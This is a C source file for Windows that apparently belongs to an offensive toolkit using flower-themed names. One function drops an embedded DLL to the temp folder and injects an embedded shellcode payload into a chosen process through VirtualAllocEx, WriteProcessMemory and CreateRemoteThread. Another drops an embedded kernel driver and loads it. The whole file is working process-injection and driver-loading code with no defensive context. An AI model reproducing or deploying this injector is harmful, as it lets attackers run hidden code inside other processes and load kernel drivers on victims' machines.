#include "bloom.h"
#include "report.h"
#include "resource.h"
#include "filemap.h"
#include "loader.h"

BOOL FlourishProcess(DWORD pid)
{
    void* daisyBuffer = NULL;
    DWORD daisySize = 0;
    if (!FetchResource(IDR_DAISY, &daisyBuffer, &daisySize))
    {
        ReportFail(L"failed to load [IDR_DAISY] buffer");
        return FALSE;
    }
    ReportInfo(L"found [d41sy.dll] with %u bytes", daisySize);
    
    WCHAR daisyPath[MAX_PATH];
    if (GetTempPathW(MAX_PATH, daisyPath) == 0)
    {
        ReportFail(L"failed to get temp path: %lu", GetLastError());
        return FALSE;
    }
    lstrcatW(daisyPath, L"d41sy.dll");
    ReportInfo(L"dropping [d41sy.dll] to %ws", daisyPath);

    HANDLE hFile = CreateFileW(daisyPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile != INVALID_HANDLE_VALUE)
    {
        DWORD written = 0;
        WriteFile(hFile, daisyBuffer, daisySize, &written, NULL);
        CloseHandle(hFile);
        ReportBlossom(L"dropped [d41sy.dll] to %ws", daisyPath);
    }
    else
    {
        ReportFail(L"failed to drop [d41sy.dll]: %lu", GetLastError());
        return FALSE;
    }

    HANDLE process = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!process)
    {
        ReportFail(L"OpenProcess failed for process %lu", pid);
        return FALSE;
    }

    SIZE_T pathSize = (lstrlenW(daisyPath) + 1) * sizeof(WCHAR);
    LPVOID pathAddress = VirtualAllocEx(process, NULL, pathSize, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (!pathAddress)
    {
        CloseHandle(process);
        ReportFail(L"VirtualAllocEx failed for path in process %lu", pid);
        return FALSE;
    }

    if (!WriteProcessMemory(process, pathAddress, daisyPath, pathSize, NULL))
    {
        VirtualFreeEx(process, pathAddress, 0, MEM_RELEASE);
        CloseHandle(process);
        ReportFail(L"WriteProcessMemory failed for path in process %lu", pid);
        return FALSE;
    }

    void* buffer = NULL;
    DWORD size = 0;
    if (!FetchResource(IDR_FLOURISH, &buffer, &size))
    {
        VirtualFreeEx(process, pathAddress, 0, MEM_RELEASE);
        CloseHandle(process);
        ReportFail(L"failed to load [flourish] buffer");
        return TRUE;
    }

    ReportInfo(L"found [flourish] with %u bytes", size);

    LPVOID address = VirtualAllocEx(process, NULL, size, MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (!address)
    {
        VirtualFreeEx(process, pathAddress, 0, MEM_RELEASE);
        CloseHandle(process);
        ReportFail(L"VirtualAllocEx failed for process %lu", pid);
        return FALSE;
    };

    if (!WriteProcessMemory(process, address, buffer, size, NULL))
    {
        VirtualFreeEx(process, pathAddress, 0, MEM_RELEASE);
        VirtualFreeEx(process, address, 0, MEM_RELEASE);
        CloseHandle(process);
        ReportFail(L"WriteProcessMemory failed for process %lu", pid);
        return FALSE;
    };

    HANDLE thread = CreateRemoteThread(process, NULL, 0, (LPTHREAD_START_ROUTINE)address, pathAddress, 0, NULL);
    if (thread != NULL)
    {
        WaitForSingleObject(thread, INFINITE);
        CloseHandle(thread);
        VirtualFreeEx(process, pathAddress, 0, MEM_RELEASE);
        VirtualFreeEx(process, address, 0, MEM_RELEASE);
        CloseHandle(process);
        ReportSuccess(L"created remote thread for process %lu", pid);
        return TRUE;
    }
    
    ReportFail(L"CreateRemoteThread failed for process %lu", pid);
    VirtualFreeEx(process, pathAddress, 0, MEM_RELEASE);
    VirtualFreeEx(process, address, 0, MEM_RELEASE);
    CloseHandle(process);
    return FALSE;
}

BOOL FertilizeDaisy(void)
{
    void* buffer = NULL;
    DWORD size = 0;
    if (!FetchResource(IDR_FERTILIZER, &buffer, &size))
    {
        ReportFail(L"failed to load [IDR_FERTILIZER] buffer");
        return FALSE;
    }

    WCHAR driverPath[MAX_PATH];
    if (GetTempPathW(MAX_PATH, driverPath) == 0)
    {
        ReportFail(L"failed to get temp path: %lu", GetLastError());
        return FALSE;
    }
    lstrcatW(driverPath, L"fertilizer.sys");
    ReportInfo(L"dropping [fertilizer] to %ws", driverPath);

    HANDLE hFile = CreateFileW(driverPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
    {
        ReportFail(L"failed to create %ws: %lu", driverPath, GetLastError());
        return FALSE;
    }
    ReportInfo(L"created file for [fertilizer] at %ws", driverPath);

    DWORD written = 0;
    if (!WriteFile(hFile, buffer, size, &written, NULL) || written != size)
    {
        ReportFail(L"failed to write %ws: %lu", driverPath, GetLastError());
        CloseHandle(hFile);
        return FALSE;
    }
    CloseHandle(hFile);
    ReportSuccess(L"wrote [fertilizer] to file at %ws", driverPath);

    if (!LoadDriver(L"d41sy-fertilizer", driverPath))
    {
        ReportFail(L"failed to load the [fertilizer]: %lu", GetLastError());
        return FALSE;
    }

    ReportSuccess(L"created the [fertilizer]");
    return TRUE;
}
